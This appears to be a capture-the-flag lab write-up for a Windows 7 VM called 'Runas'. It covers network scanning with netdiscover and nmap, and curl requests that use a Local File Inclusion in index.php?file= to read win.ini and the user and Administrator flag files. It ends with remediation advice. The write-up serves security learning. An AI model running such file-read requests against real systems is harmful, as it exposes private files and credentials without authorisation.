```markdown
# Runas — Windows 7 Professional (172.20.10.2)

## Overview

| Item | Value |
|---|---|
| Target IP | `172.20.10.2` |
| Hostname | `RUNAS-PC` / `runas-PC` |
| OS | Windows 7 Professional SP1 (7601) |
| Web server | Apache 2.4.57 (Win64), PHP 7.2.0 |
| Interesting ports | `80`, `135`, `139`, `445`, `3389`, `5357`, RPC |
| Users identified | `runas`, `Administrator` |
| Main issue | Local File Inclusion in `index.php?file=` |
| Result | Read `user.txt` and `root.txt` directly through LFI |

---

## 1. Host Discovery and Enumeration

The target was discovered on the `172.20.10.0/24` network with `netdiscover`:

```bash
sudo netdiscover -r 172.20.10.0/24
```

The host `172.20.10.2` was identified with an Oracle VirtualBox MAC address. A full TCP/service scan was then performed:

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.2
```

Key findings:

- `80/tcp` — Apache httpd `2.4.57` on Windows, PHP `7.2.0`
- `135/tcp`, `139/tcp`, `445/tcp` — Windows RPC/SMB
- `3389/tcp` — RDP
- `5357/tcp` — Microsoft HTTPAPI
- SMB information disclosed:
  - Computer name: `RUNAS-PC`
  - OS: Windows 7 Professional SP1
  - Workgroup: `WORKGROUP`

The Windows desktop exposes two user profiles: `Administrator` and `runas`.

![alt text](image.png)

---

## 2. Web Enumeration

The web root is served by Apache/PHP:

```bash
curl -i http://172.20.10.2/
```

Nmap reported the page title as `Index of /`. The main application is `index.php`. When the `file` parameter is omitted, the page returns the message:

```text
There is no going back!
?file=
```

![alt text](image-1.png)

The `file` parameter appears to be passed directly to a file-read/include function. This is a Local File Inclusion / arbitrary file read issue.

A quick check against a known Windows file confirms file reading:

```bash
curl 'http://172.20.10.2/index.php?file=/windows/win.ini'
```

The response contains Windows INI content, confirming that the parameter can read local files.

---

## 3. Exploitation — Local File Inclusion

### User flag

The user flag is located on the `runas` user's desktop. The LFI can read it directly:

```bash
curl 'http://172.20.10.2/index.php?file=/users/runas/desktop/user.txt'
```

Or in a browser:

```text
http://172.20.10.2/index.php?file=/users/runas/desktop/user.txt
```

The returned value is the `user.txt` flag.

### Administrator / root flag

The Administrator flag is stored on the Administrator desktop:

```bash
curl 'http://172.20.10.2/index.php?file=/users/Administrator/desktop/root.txt'
```

Or in a browser:

```text
http://172.20.10.2/index.php?file=/users/Administrator/desktop/root.txt
```

In this lab the Apache/PHP service context was able to read the Administrator desktop file directly, so no separate privilege-escalation step was required to retrieve `root.txt`.

---

## 4. Summary

1. Enumerated the network and found `172.20.10.2`.
2. Identified a Windows 7 Professional SP1 host named `RUNAS-PC`.
3. Found Apache/PHP on port `80` and SMB/RDP services.
4. Discovered an unauthenticated file-read vulnerability in `index.php?file=`.
5. Used the LFI to read:
   - `/users/runas/desktop/user.txt`
   - `/users/Administrator/desktop/root.txt`
6. Retrieved both flags without needing an interactive shell.

---

## 5. Remediation

- Validate the `file` parameter against an allowlist of permitted files.
- Normalize paths with `realpath()` and ensure they remain inside the intended base directory.
- Reject path traversal sequences such as `../` and absolute Windows paths.
- Disable unnecessary PHP wrappers if they are not required.
- Run the web service under a least-privileged account so that it cannot read `Administrator` desktop files.
```